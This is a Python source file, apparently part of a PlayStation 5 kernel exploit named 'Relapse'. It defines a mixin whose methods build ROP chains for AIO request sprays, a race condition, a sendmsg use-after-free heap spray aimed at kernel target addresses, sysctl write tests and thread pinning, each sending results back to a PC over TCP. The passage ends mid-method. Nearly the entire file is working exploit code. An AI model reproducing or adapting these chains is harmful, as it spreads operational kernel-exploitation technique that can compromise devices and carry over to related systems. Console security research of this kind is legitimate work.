"""Relapse exploit ROP chain stages — mixin class with all stage_* builders.

Each stage builds a self-contained ROP chain that the PS5 executes, then
sends results back to the PC over the TCP back-channel.

This module is a mixin: RelapseStageMixin is inherited by RelapseOrchestrator
in relapse.py, which provides __init__, _new_rop, _reload_dest, etc.
"""
import struct

from rop import AF_UNIX, AIO_REQ_SIZE, SOCK_STREAM


class RelapseStageMixin:
    """All stage_* methods for the relapse exploit.

    Expects the host class to provide:
      self.N, self.LC, self.LK, self.kbase, self.ro, self.tune
      self.SCRATCH, self.CONN_FD_LOC, self.RELOAD_SIZE
      self._new_rop(), self._reload_dest(), self.kaddr()
      self.diag (bool): when True, stages emit TCP checkpoint markers
    """

    diag = False

    def _diag_marker(self, r, tag8):
        """Emit an 8-byte TCP checkpoint if diag mode is on."""
        if self.diag:
            r.notif_tcp_later(tag8.ljust(8, b'_')[:8])

    # ── Helpers ──────────────────────────────────────────────────────

    def _place_string(self, r, s):
        if isinstance(s, str):
            s = s.encode()
        return r.place(s + b'\x00')

    def _place_u32(self, r, v):
        return r.place(struct.pack('<I', v))

    def _place_u64(self, r, v):
        return r.place_qw(v)

    def stage_relocate_workarea(self, size=0x20000):
        """Allocate private RW space and let the host select the next chain.

        This stage executes in the original CHAIN_B. Both the mmap result and
        the host-selected destination live in the stage's own chain data, so
        it never writes to the old SCRATCH or CHAIN_A pool addresses.
        """
        print(f'[relapse] Stage: relocate_workarea (size={size:#x})')
        r = self._new_rop()
        LK = r.fw.lk
        if self.diag:
            r.align()
            reloc_marker = r.notif_slot()
        self._diag_marker(r, b'S:RELOC ')

        # Same anonymous mmap flags used by stage_mmap_fd for RW staging.
        r.align()
        r.set_r8(0xFFFFFFFF)             # fd = -1
        r.pop_rdi(0)                      # addr = NULL
        r.pop_rdx(3)                      # PROT_READ | PROT_WRITE
        r.pop_rsi(size)
        r.pop_rcx(0x1002)                 # MAP_PRIVATE | MAP_ANON
        r.call_lk('mmap')
        result_store_slot = r.pos() + 8
        r.pop_rdi(0)
        r.store()
        self._diag_marker(r, b'R:MMAPOK')

        send_buf_slot = r.tcp_send(8)

        # Receive one 8-byte destination chosen by the host. The host can
        # select the old CHAIN_A when mmap fails, allowing normal cleanup.
        r.align()
        fd_copy_dst = r.pos() + 8
        r.pop_rdi(0)
        r.pop_rdx(8)
        r.pop_rsi(self.CONN_FD_LOC)
        r.call_n(r.fw.sn['plt_memcpy'])
        self._diag_marker(r, b'R:FDCPY ')

        r.align()
        r.set_r8(0)
        r.pop_rax(0x1D)                   # recvfrom
        selected_fd_slot = r.target()
        r.pop_rdi(0)
        r.pop_rdx(8)
        selected_buf_slot = r.pos() + 8
        r.pop_rsi(0)
        r.pop_rcx(0x40)                   # MSG_WAITALL
        r.qw(r.LK_base + LK['clean_syscall'])
        self._diag_marker(r, b'R:SELREC')
        r.set(fd_copy_dst, r.addr(selected_fd_slot))

        source_slots = r.reload_loop_selected(
            size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC,
            checkpoint_prefix=b'R:' if self.diag else None)

        # These slots follow the terminal reload sequence; they are data only.
        result_data = r.zeros(8)
        selected_data = r.zeros(8)
        r.set(result_store_slot, r.addr(result_data))
        r.set(send_buf_slot, r.addr(result_data))
        r.set(selected_buf_slot, r.addr(selected_data))
        for slot in source_slots:
            r.set(slot, r.addr(selected_data))
        if self.diag:
            r.set(reloc_marker, r.addr(r.place(b'RELAPSE RELOC\x00')))
        return r.build(auto_ending=False)

    def stage_copy_conn_fd(self, new_fd_loc):
        """Move the accepted TCP fd out of libSceNet's pool, then ACK it."""
        print(f'[relapse] Stage: copy_conn_fd (dest={new_fd_loc:#x})')
        r = self._new_rop()
        if self.diag:
            r.align()
            copy_marker = r.notif_slot()
        self._diag_marker(r, b'S:COPYF ')
        r.pop_rdi(new_fd_loc)
        r.pop_rdx(8)
        r.pop_rsi(self.CONN_FD_LOC)
        r.call_n(r.fw.sn['plt_memcpy'])

        send_buf_slot = r.tcp_send(8)
        r.set(send_buf_slot, new_fd_loc)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                      conn_fd_loc=self.CONN_FD_LOC)
        if self.diag:
            r.set(copy_marker, r.addr(r.place(b'RELAPSE COPYFD\x00')))
        return r.build(auto_ending=False)

    def _place_mib(self, r, mib):
        data = b''.join(struct.pack('<i', m) for m in mib)
        return r.place(data)

    def _emit_aio_read_on_fd(self, r, fd_addr, req_buf, sink_buf, id_out):
        LOAD = r._lc(r.fw.lc['load_rdi'])
        r.pop_rax(0); r.pop_rdi(req_buf); r.store()
        r.pop_rax(1); r.pop_rdi(req_buf + 0x08); r.store()
        r.pop_rax(sink_buf); r.pop_rdi(req_buf + 0x10); r.store()
        r.pop_rax(0); r.pop_rdi(req_buf + 0x18); r.store()
        r.pop_rdi(fd_addr)
        r.qw(LOAD)
        r.pop_rdi(req_buf + 0x20); r.store()
        r.align()
        r.pop_rdi(req_buf); r.pop_rdx(3)
        r.pop_rsi(1); r.pop_rcx(id_out)
        r.call_lk('aio_submit_read')

    def _emit_socketpair_aio(self, r, pair_addr, req_buf, sink_buf, id_out):
        LOAD = r._lc(r.fw.lc['load_rdi'])
        r.align()
        r.pop_rdi(AF_UNIX); r.pop_rdx(0)
        r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_addr)
        r.call_lk('socketpair')
        r.pop_rax(0)
        r.pop_rdi(req_buf + 0x00); r.store()
        r.pop_rax(1)
        r.pop_rdi(req_buf + 0x08); r.store()
        r.pop_rax(sink_buf)
        r.pop_rdi(req_buf + 0x10); r.store()
        r.pop_rax(0)
        r.pop_rdi(req_buf + 0x18); r.store()
        r.pop_rdi(pair_addr)
        r.qw(LOAD)
        r.pop_rdi(req_buf + 0x20); r.store()
        r.align()
        r.pop_rdi(req_buf); r.pop_rdx(3)
        r.pop_rsi(1); r.pop_rcx(id_out)
        r.call_lk('aio_submit_read')

    def _emit_cpuset_jop(self, r, syscall_nr, mask_addr):
        r.align()
        r.set_r8(mask_addr)
        r.pop_rax(syscall_nr)
        r.pop_rdi(3)
        r.pop_rdx(0xFFFFFFFFFFFFFFFF)
        r.pop_rsi(1)
        r.pop_rcx(0x10)
        r.qw(r._lk('clean_syscall'))

    # ── AIO cleanup ──────────────────────────────────────────────────

    def stage_aio_cleanup(self, ids_data, count):
        """Cancel + delete AIO requests and close their socketpair fds.
        ids_data: bytes with count uint32 AIO IDs.
        Returns 8B: [cancel_rv(4), delete_rv(4)]."""
        print(f'[relapse] Stage: aio_cleanup ({count} IDs)')
        r = self._new_rop()
        self._diag_marker(r, b'S:AIO_CL')
        S = self.SCRATCH
        ids_addr = S + 0x1200
        states_buf = S + 0x1400
        result = S + 0x1F00

        # Write IDs to SCRATCH
        for i in range(count):
            gid = struct.unpack_from('<I', ids_data, i * 4)[0]
            r.pop_rax(gid)
            r.pop_rdi(ids_addr + i * 4); r.store()

        # Cancel all (do NOT delete — the AIO spray memory overlaps with
        # sysctl OID nodes; freeing it corrupts the sysctl tree and crashes)
        r.align()
        r.pop_rdi(ids_addr); r.pop_rdx(states_buf); r.pop_rsi(count)
        r.call_lk('aio_multi_cancel')
        r.pop_rdi(result); r.store()
        r.pop_rax(0)
        r.pop_rdi(result + 4); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_close_fds(self, fds):
        """Close a list of file descriptors. Returns 4B: [count(4)]."""
        print(f'[relapse] Stage: close_fds ({len(fds)} fds)')
        r = self._new_rop()
        self._diag_marker(r, b'S:CLOSE_')
        S = self.SCRATCH
        result = S + 0x1F00

        for fd in fds:
            r.align()
            r.pop_rdi(fd)
            r.call_lk('close')

        r.pop_rax(len(fds))
        r.pop_rdi(result); r.store()
        buf_slot = r.tcp_send(4)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    # ── AIO setup stages ────────────────────────────────────────────

    def stage_get_affinity(self):
        print('[relapse] Stage: get_affinity')
        r = self._new_rop()
        self._diag_marker(r, b'S:GET_AF')
        S = self.SCRATCH
        mask_addr = S + 0x1E80
        result_addr = S + 0x1F20
        r.pop_rax(0)
        r.pop_rdi(mask_addr); r.store()
        r.pop_rdi(mask_addr + 8); r.store()
        self._emit_cpuset_jop(r, 0x1E7, mask_addr)
        r.pop_rdi(result_addr); r.store()
        rv_slot = r.tcp_send(4)
        r.set(rv_slot, result_addr)
        mk_slot = r.tcp_send(16)
        r.set(mk_slot, mask_addr)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_park_workers(self, batch_idx, n_per_batch=4):
        print(f'[relapse] Stage: park_workers #{batch_idx} ({n_per_batch})')
        r = self._new_rop()
        self._diag_marker(r, b'S:PARK_W')
        S = self.SCRATCH
        park_fd_addr = S + 0x700
        pair_buf = S + 0x710
        req_buf = S + 0x720
        sink_buf = S + 0x760
        park_ids = S + 0x780
        if batch_idx == 0:
            r.align()
            r.pop_rdi(AF_UNIX); r.pop_rdx(0)
            r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_buf)
            r.call_lk('socketpair')
            LOAD = r._lc(r.fw.lc['load_rdi'])
            r.pop_rdi(pair_buf)
            r.qw(LOAD)
            r.pop_rdi(park_fd_addr); r.store()
        for i in range(n_per_batch):
            self._emit_aio_read_on_fd(
                r, park_fd_addr, req_buf, sink_buf,
                park_ids + (batch_idx * n_per_batch + i) * 4)
        r.pop_rax(0x0BADC0DE + batch_idx)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(4)
        r.set(buf_slot, S + 0x1F20)
        # Return park socketpair fds (8 bytes, only valid for batch 0)
        buf_slot2 = r.tcp_send(8)
        r.set(buf_slot2, pair_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_setup_batch(self, batch_idx, n_per_batch=4):
        n = n_per_batch
        print(f'[relapse] Stage: setup_batch #{batch_idx} ({n} pairs)')
        r = self._new_rop()
        self._diag_marker(r, b'S:SETUP_')
        S = self.SCRATCH
        pair_buf = S + batch_idx * n * 8
        sink_buf = S + 0x800
        req_buf = S + 0x840
        claim_ids = S + 0x900
        states_buf = S + 0xB00
        for i in range(n):
            self._emit_socketpair_aio(
                r, pair_addr=pair_buf + i * 8,
                req_buf=req_buf, sink_buf=sink_buf,
                id_out=claim_ids + i * 4)
        r.sleep(200000)
        r.align()
        r.pop_rdi(claim_ids); r.pop_rdx(states_buf)
        r.pop_rsi(n)
        r.call_lk('aio_multi_poll')
        r.pop_rax(n)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(4)
        r.set(buf_slot, S + 0x1F20)
        buf_slot2 = r.tcp_send(n * 4)
        r.set(buf_slot2, claim_ids)
        buf_slot3 = r.tcp_send(n * 4)
        r.set(buf_slot3, states_buf)
        buf_slot4 = r.tcp_send(n * 8)  # socketpair fds (2 ints per pair)
        r.set(buf_slot4, pair_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    # ── Race stages ─────────────────────────────────────────────────

    def stage_race_load(self, group_ids_data, group_count, target1_rva, target2_rva):
        print('[relapse] Stage: race_load')
        r = self._new_rop()
        self._diag_marker(r, b'S:RACE_L')
        S = self.SCRATCH
        t = self.tune
        nodes_buf = S + 0xC00
        group_ids_addr = S + 0x1200
        timeout_buf = S + 0x1F00
        template = S + 0x1F30
        req_size = AIO_REQ_SIZE
        n_reqs = t['requests']
        for i in range(group_count):
            gid = struct.unpack_from('<I', group_ids_data, i * 4)[0]
            r.pop_rax(gid)
            r.pop_rdi(group_ids_addr + i * 4); r.store()
        r.pop_rax(t['wait_timeout_us'])
        r.pop_rdi(timeout_buf); r.store()
        r.pop_rax(0)
        r.pop_rdi(timeout_buf + 8); r.store()
        r.pop_rax(0)
        r.pop_rdi(template + 0x00); r.store()
        r.pop_rdi(template + 0x08); r.store()
        r.pop_rdi(template + 0x10); r.store()
        r.pop_rdi(template + 0x18); r.store()
        r.pop_rax(0xFFFFFFFF)
        r.pop_rdi(template + 0x20); r.store()
        for i in range(n_reqs):
            r.align()
            r.pop_rdi(nodes_buf + i * req_size)
            r.pop_rdx(req_size)
            r.pop_rsi(template)
            r.call_n(r.fw.sn['plt_memcpy'])
        r.pop_rax(self.kaddr(target1_rva))
        r.pop_rdi(nodes_buf + 0x00); r.store()
        r.pop_rax(self.kaddr(target2_rva))
        r.pop_rdi(nodes_buf + 0x08); r.store()
        r.pop_rax(self.kaddr(self.ro['node_mutex']))
        r.pop_rdi(nodes_buf + 0x10); r.store()
        r.pop_rax(0x0ACE0001)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(4)
        r.set(buf_slot, S + 0x1F20)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_race_fire(self, group_count, skip_aio_spray=False):
        label = 'sendmsg' if skip_aio_spray else 'full'
        print(f'[relapse] Stage: race_fire ({label})')
        r = self._new_rop()
        self._diag_marker(r, b'S:RACE_F')
        S = self.SCRATCH
        t = self.tune
        nodes_buf = S + 0xC00
        group_ids_addr = S + 0x1200
        states_buf = S + 0x1400
        spray_ids = S + 0x1600
        n_reqs = t['requests']
        churn_size = n_reqs * 0x38
        churn_req = (0x80000000 | (churn_size << 16) | 0x4101) & 0xFFFFFFFF
        for _ in range(t['churn_before']):
            r.ioctl_n(0xFFFFFFFF, churn_req, nodes_buf)
        timeout_buf = S + 0x1F00
        r.aio_multi_wait_mode0(group_ids_addr, group_count,
                                states_buf, timeout_buf)
        r.pop_rdi(S + 0x1F20); r.store()
        for _ in range(t['churn_after']):
            r.ioctl_n(0xFFFFFFFF, churn_req, nodes_buf)
        if not skip_aio_spray:
            for i in range(t['sprays']):
                r.align()
                r.pop_rdi(nodes_buf); r.pop_rdx(3)
                r.pop_rsi(n_reqs); r.pop_rcx(spray_ids + i * n_reqs * 4)
                r.call_lk('aio_submit_read')
                if i == 0:
                    r.pop_rdi(S + 0x1F24); r.store()
        r.align()
        r.pop_rdi(group_ids_addr); r.pop_rdx(states_buf)
        r.pop_rsi(group_count)
        r.call_lk('aio_multi_poll')
        rv_slot = r.tcp_send(8)
        r.set(rv_slot, S + 0x1F20)
        st_slot = r.tcp_send(group_count * 4)
        r.set(st_slot, states_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    # ── Sysctl stages ───────────────────────────────────────────────

    def stage_name_to_mib(self, name):
        """Resolve sysctl name → numeric MIB via sysctl.name2oid.
        Returns 20B: [rv(4), mib[0](4), mib[1](4), mib[2](4), mib[3](4)]."""
        print(f'[relapse] Stage: name_to_mib ({name})')
        r = self._new_rop()
        self._diag_marker(r, b'S:NAME_T')
        S = self.SCRATCH
        mib_buf = S + 0x1E00
        lenp = S + 0x1E40
        name_mib = S + 0x1E50
        result = S + 0x1F00
        r.pop_rax(0); r.pop_rdi(name_mib); r.store()
        r.pop_rax(3); r.pop_rdi(name_mib + 4); r.store()
        r.pop_rax(0x60); r.pop_rdi(lenp); r.store()
        name_addr = S + 0x1E70
        name_bytes = name.encode()
        for i in range(0, len(name_bytes), 8):
            chunk = name_bytes[i:i+8].ljust(8, b'\x00')
            val = struct.unpack('<Q', chunk)[0]
            r.pop_rax(val); r.pop_rdi(name_addr + i); r.store()
        if len(name_bytes) % 8 == 0:
            r.pop_rax(0); r.pop_rdi(name_addr + len(name_bytes)); r.store()
        r.align()
        r.pop_rdi(name_mib); r.pop_rdx(mib_buf)
        r.pop_rsi(2); r.pop_rcx(lenp)
        r.call_lk('__sysctl')
        r.pop_rdi(result); r.store()
        # Send rv + mib data: copy mib_buf to result+4, then send 20 bytes
        r.align()
        r.pop_rdi(result + 4); r.pop_rdx(16); r.pop_rsi(mib_buf)
        r.call_n(r.fw.sn['plt_memcpy'])
        buf_slot = r.tcp_send(20)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_write_test(self, name, test_value=0x41414141):
        print(f'[relapse] Stage: write_test ({name}, 0x{test_value:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:WRITE_')
        S = self.SCRATCH
        out_buf = S + 0x1F00
        lenp = S + 0x1F10
        val_buf = S + 0x1F18
        r.pop_rax(0)
        r.pop_rdi(out_buf); r.store()
        r.pop_rdi(out_buf + 4); r.store()
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        na_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rdi(out_buf + 8); r.store()
        r.pop_rax(test_value)
        r.pop_rdi(val_buf); r.store()
        r.align()
        r.set_r8(4)
        nw_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0); r.pop_rcx(val_buf)
        r.call_lk('sysctlbyname')
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        nr_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf + 4); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        buf_slot = r.tcp_send(12)
        r.set(buf_slot, out_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_off = r.place(name.encode() + b'\x00')
        r.set(na_slot, r.addr(name_off))
        r.set(nw_slot, r.addr(name_off))
        r.set(nr_slot, r.addr(name_off))
        return r.build(auto_ending=False)

    def stage_cancel_read(self, group_ids_data, cancel_index, name):
        print(f'[relapse] Stage: cancel #{cancel_index} + read')
        r = self._new_rop()
        self._diag_marker(r, b'S:CANCEL')
        S = self.SCRATCH
        states_buf = S + 0xD00
        out_buf = S + 0x1F00
        lenp = S + 0x1F10
        gid = struct.unpack_from('<I', group_ids_data, cancel_index * 4)[0]
        r.align()
        cancel_rdi = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(states_buf); r.pop_rsi(1)
        r.call_lk('aio_multi_cancel')
        r.pop_rdi(out_buf); r.store()
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        na_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf + 4); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        buf_slot = r.tcp_send(8)
        r.set(buf_slot, out_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        gid_off = r.place(struct.pack('<I', gid))
        name_off = r.place(name.encode() + b'\x00')
        r.set(cancel_rdi, r.addr(gid_off))
        r.set(na_slot, r.addr(name_off))
        return r.build(auto_ending=False)

    def stage_pin_cpu(self, core=9):
        """Pin thread to a CPU core and set real-time priority.
        Matches wobkot's pin_to_core + set_rtprio."""
        print(f'[relapse] Stage: pin_cpu (core={core}, rtprio=REALTIME)')
        r = self._new_rop()
        self._diag_marker(r, b'S:PIN_C_')
        S = self.SCRATCH

        SYS_CPUSET_SETAFFINITY = 0x1E8
        CPU_LEVEL_WHICH = 3
        CPU_WHICH_TID = 1
        cpuset_buf = S + 0xA00
        r.pop_rax(1 << core)
        r.pop_rdi(cpuset_buf); r.store()
        r.pop_rax(0)
        r.pop_rdi(cpuset_buf + 8); r.store()
        r.align()
        r.pop_rax(SYS_CPUSET_SETAFFINITY)
        r.set_args(CPU_LEVEL_WHICH, CPU_WHICH_TID, 0xFFFFFFFFFFFFFFFF, 16)
        r.set_r8(cpuset_buf)
        r.qw(r._lk('clean_syscall'))

        SYS_RTPRIO_THREAD = 0x1D2
        RTP_SET = 1
        RTP_PRIO_REALTIME = 2
        rtprio_buf = S + 0xA20
        r.pop_rax((0x100 << 16) | RTP_PRIO_REALTIME)
        r.pop_rdi(rtprio_buf); r.store()
        r.align()
        r.pop_rax(SYS_RTPRIO_THREAD)
        r.set_args(RTP_SET, 0, rtprio_buf)
        r.qw(r._lk('clean_syscall'))

        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_unpin_cpu(self):
        """Restore normal scheduling: all cores, no rtprio."""
        print('[relapse] Stage: unpin_cpu')
        r = self._new_rop()
        self._diag_marker(r, b'S:UNPIN_')
        S = self.SCRATCH

        SYS_CPUSET_SETAFFINITY = 0x1E8
        CPU_LEVEL_WHICH = 3
        CPU_WHICH_TID = 1
        cpuset_buf = S + 0xA00
        r.pop_rax(0xFFFFFFFFFFFFFFFF)
        r.pop_rdi(cpuset_buf); r.store()
        r.pop_rdi(cpuset_buf + 8); r.store()
        r.align()
        r.pop_rax(SYS_CPUSET_SETAFFINITY)
        r.set_args(CPU_LEVEL_WHICH, CPU_WHICH_TID, 0xFFFFFFFFFFFFFFFF, 16)
        r.set_r8(cpuset_buf)
        r.qw(r._lk('clean_syscall'))

        SYS_RTPRIO_THREAD = 0x1D2
        RTP_SET = 1
        rtprio_buf = S + 0xA20
        r.pop_rax(0)
        r.pop_rdi(rtprio_buf); r.store()
        r.align()
        r.pop_rax(SYS_RTPRIO_THREAD)
        r.set_args(RTP_SET, 0, rtprio_buf)
        r.qw(r._lk('clean_syscall'))

        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_setup_spray_socket(self):
        """Create a socketpair for the sendmsg UAF spray.
        Returns 8B: [spray_fd0(4), spray_fd1(4)]."""
        print('[relapse] Stage: setup_spray_socket')
        r = self._new_rop()
        self._diag_marker(r, b'S:SPRAYS')
        S = self.SCRATCH
        spray_pair = S + 0xB00
        r.align()
        r.pop_rdi(AF_UNIX); r.pop_rdx(0)
        r.pop_rsi(SOCK_STREAM); r.pop_rcx(spray_pair)
        r.call_lk('socketpair')
        buf_slot = r.tcp_send(8)
        r.set(buf_slot, spray_pair)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_race_fire_spray_and_test(self, group_count, group_ids_data,
                                       cancel_index, spray_fd,
                                       target_kaddr, mutex_kaddr,
                                       name, num_reqs, test_value=0x41414141,
                                       spray_count=0x100):
        """Combined multi_wait + sendmsg spray + cancel + sysctl test.

        Eliminates the TCP round-trip between race_fire and spray_cancel,
        so the freed waiter is sprayed immediately without a gap."""
        print(f'[relapse] Stage: race_fire_spray #{cancel_index}')
        r = self._new_rop()
        self._diag_marker(r, b'S:RFSP__')
        S = self.SCRATCH
        group_ids_addr = S + 0x1200
        states_buf = S + 0x1400

        timeout_buf = S + 0x1F00
        r.aio_multi_wait_mode0(group_ids_addr, group_count,
                                states_buf, timeout_buf)
        r.pop_rdi(S + 0x1F20); r.store()

        iov_buf = S + 0xE00
        msghdr_buf = S + 0xD10

        waiter_size = num_reqs * 0x38
        iov_size = (waiter_size + 15) & ~15
        iov_count = iov_size // 16

        r.pop_rax(target_kaddr)
        r.pop_rdi(iov_buf + 0x00); r.store()
        r.pop_rax(0)
        r.pop_rdi(iov_buf + 0x08); r.store()
        r.pop_rax(mutex_kaddr)
        r.pop_rdi(iov_buf + 0x10); r.store()
        r.pop_rax(0)
        r.pop_rdi(iov_buf + 0x18); r.store()

        r.pop_rax(0)
        r.pop_rdi(msghdr_buf + 0x00); r.store()
        r.pop_rdi(msghdr_buf + 0x08); r.store()
        r.pop_rax(iov_buf)
        r.pop_rdi(msghdr_buf + 0x10); r.store()
        r.pop_rax(iov_count)
        r.pop_rdi(msghdr_buf + 0x18); r.store()
        r.pop_rax(0)
        r.pop_rdi(msghdr_buf + 0x20); r.store()
        r.pop_rdi(msghdr_buf + 0x28); r.store()

        SYS_SENDMSG = 0x1C
        for _ in range(spray_count):
            r.align()
            r.pop_rax(SYS_SENDMSG)
            r.set_args(spray_fd, msghdr_buf, 0)
            r.qw(r._lk('clean_syscall'))

        gid = struct.unpack_from('<I', group_ids_data, cancel_index * 4)[0]
        r.align()
        cancel_rdi = r.pos() + 8
        r.pop_rdi(0)
        r.pop_rdx(states_buf); r.pop_rsi(1)
        r.call_lk('aio_multi_cancel')

        out_buf = S + 0x1F00
        lenp = S + 0x1F10
        val_buf = S + 0x1F18
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        na_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rax(test_value)
        r.pop_rdi(val_buf); r.store()
        r.align()
        r.set_r8(4)
        nw_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0); r.pop_rcx(val_buf)
        r.call_lk('sysctlbyname')
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        nr_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf + 4); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rdi(out_buf + 8); r.store()
        buf_slot = r.tcp_send(12)
        r.set(buf_slot, out_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        gid_off = r.place(struct.pack('<I', gid))
        name_off = r.place(name.encode() + b'\x00')
        r.set(cancel_rdi, r.addr(gid_off))
        r.set(na_slot, r.addr(name_off))
        r.set(nw_slot, r.addr(name_off))
        r.set(nr_slot, r.addr(name_off))
        return r.build(auto_ending=False)

    def stage_cancel_spray_and_test(self, group_ids_data, cancel_index,
                                    spray_fd, target_kaddr, mutex_kaddr,
                                    name, num_reqs, test_value=0x41414141,
                                    spray_count=0x100):
        """Wobkot-style sendmsg spray + cancel + sysctl write test.

        Before cancelling, sprays the freed aio_waiter memory with iovec
        data containing the target address, so the cancel decrements it."""
        print(f'[relapse] Stage: spray_cancel #{cancel_index} + write_test')
        r = self._new_rop()
        self._diag_marker(r, b'S:CANCEL')
        S = self.SCRATCH
        states_buf = S + 0xD00
        out_buf = S + 0x1F00
        lenp = S + 0x1F10
        val_buf = S + 0x1F18

        # Build iovec array and msghdr in scratch memory.
        # iovec: { iov_base(8), iov_len(8) } = 16 bytes each
        # waiter_size = num_reqs * 0x38, iov_count = align_up(waiter_size, 16) / 16
        waiter_size = num_reqs * 0x38
        iov_size = (waiter_size + 15) & ~15
        iov_count = iov_size // 16
        iov_buf = S + 0xE00
        msghdr_buf = S + 0xD10

        # Build iovec[0] = {target_kaddr, 0}, iovec[1] = {mutex_kaddr, 0}
        # store writes 8 bytes at [RDI], so use 8-byte aligned offsets.
        r.pop_rax(target_kaddr)
        r.pop_rdi(iov_buf + 0x00); r.store()
        r.pop_rax(0)
        r.pop_rdi(iov_buf + 0x08); r.store()
        r.pop_rax(mutex_kaddr)
        r.pop_rdi(iov_buf + 0x10); r.store()
        r.pop_rax(0)
        r.pop_rdi(iov_buf + 0x18); r.store()

        # Build msghdr (FreeBSD 64-bit):
        #   +0x00: msg_name(8)=0  +0x08: msg_namelen(4)=0 +pad(4)
        #   +0x10: msg_iov(8)     +0x18: msg_iovlen(4) +pad(4)
        #   +0x20: msg_control(8) +0x28: msg_controllen(4) + msg_flags(4)
        r.pop_rax(0)
        r.pop_rdi(msghdr_buf + 0x00); r.store()
        r.pop_rdi(msghdr_buf + 0x08); r.store()
        r.pop_rax(iov_buf)
        r.pop_rdi(msghdr_buf + 0x10); r.store()
        r.pop_rax(iov_count)
        r.pop_rdi(msghdr_buf + 0x18); r.store()
        r.pop_rax(0)
        r.pop_rdi(msghdr_buf + 0x20); r.store()
        r.pop_rdi(msghdr_buf + 0x28); r.store()

        # Spray: sendmsg(spray_fd, msghdr_buf, 0) × spray_count
        SYS_SENDMSG = 0x1C
        for _ in range(spray_count):
            r.align()
            r.pop_rax(SYS_SENDMSG)
            r.set_args(spray_fd, msghdr_buf, 0)
            r.qw(r._lk('clean_syscall'))

        # Cancel one group
        gid = struct.unpack_from('<I', group_ids_data, cancel_index * 4)[0]
        r.align()
        cancel_rdi = r.pos() + 8
        r.pop_rdi(0)
        r.pop_rdx(states_buf); r.pop_rsi(1)
        r.call_lk('aio_multi_cancel')

        # Sysctl read → write → read (same as stage_cancel_and_test)
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        na_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rax(test_value)
        r.pop_rdi(val_buf); r.store()
        r.align()
        r.set_r8(4)
        nw_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0); r.pop_rcx(val_buf)
        r.call_lk('sysctlbyname')
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        nr_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf + 4); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rdi(out_buf + 8); r.store()
        buf_slot = r.tcp_send(12)
